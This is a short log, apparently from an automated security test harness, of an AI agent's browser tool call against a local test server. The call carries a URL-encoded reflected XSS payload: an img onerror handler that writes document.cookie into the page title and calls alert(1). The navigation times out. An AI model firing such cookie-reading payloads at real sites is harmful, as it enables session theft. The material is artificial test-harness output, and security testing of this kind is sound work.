# Tool Call Report: use_browser

## Basic Info

- **Tool**: use_browser
- **Task**: 1-5
- **Identifier**: navigate_payload_nonblocking_c
- **Call ID**: 3Io4PuzhBDjw4dyjgZAwhgER9cj

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
headless: "yes"
op: open
session: ai-browser
timeout: 15
url: http://127.0.0.1:32823/page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3D%22document.title%3Ddocument.cookie%3Balert(1)%22%3E
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] browser opened, session=ai-browser, headless=true
[error] failed to navigate to http://127.0.0.1:32823/page?name=%22%3E%3Cimg%20src%3Dx%20onerror%3D%22document.title%3Ddocument.cookie%3Balert(1)%22%3E: wait page load: context deadline exceeded
``````````

## STDERR

(empty)
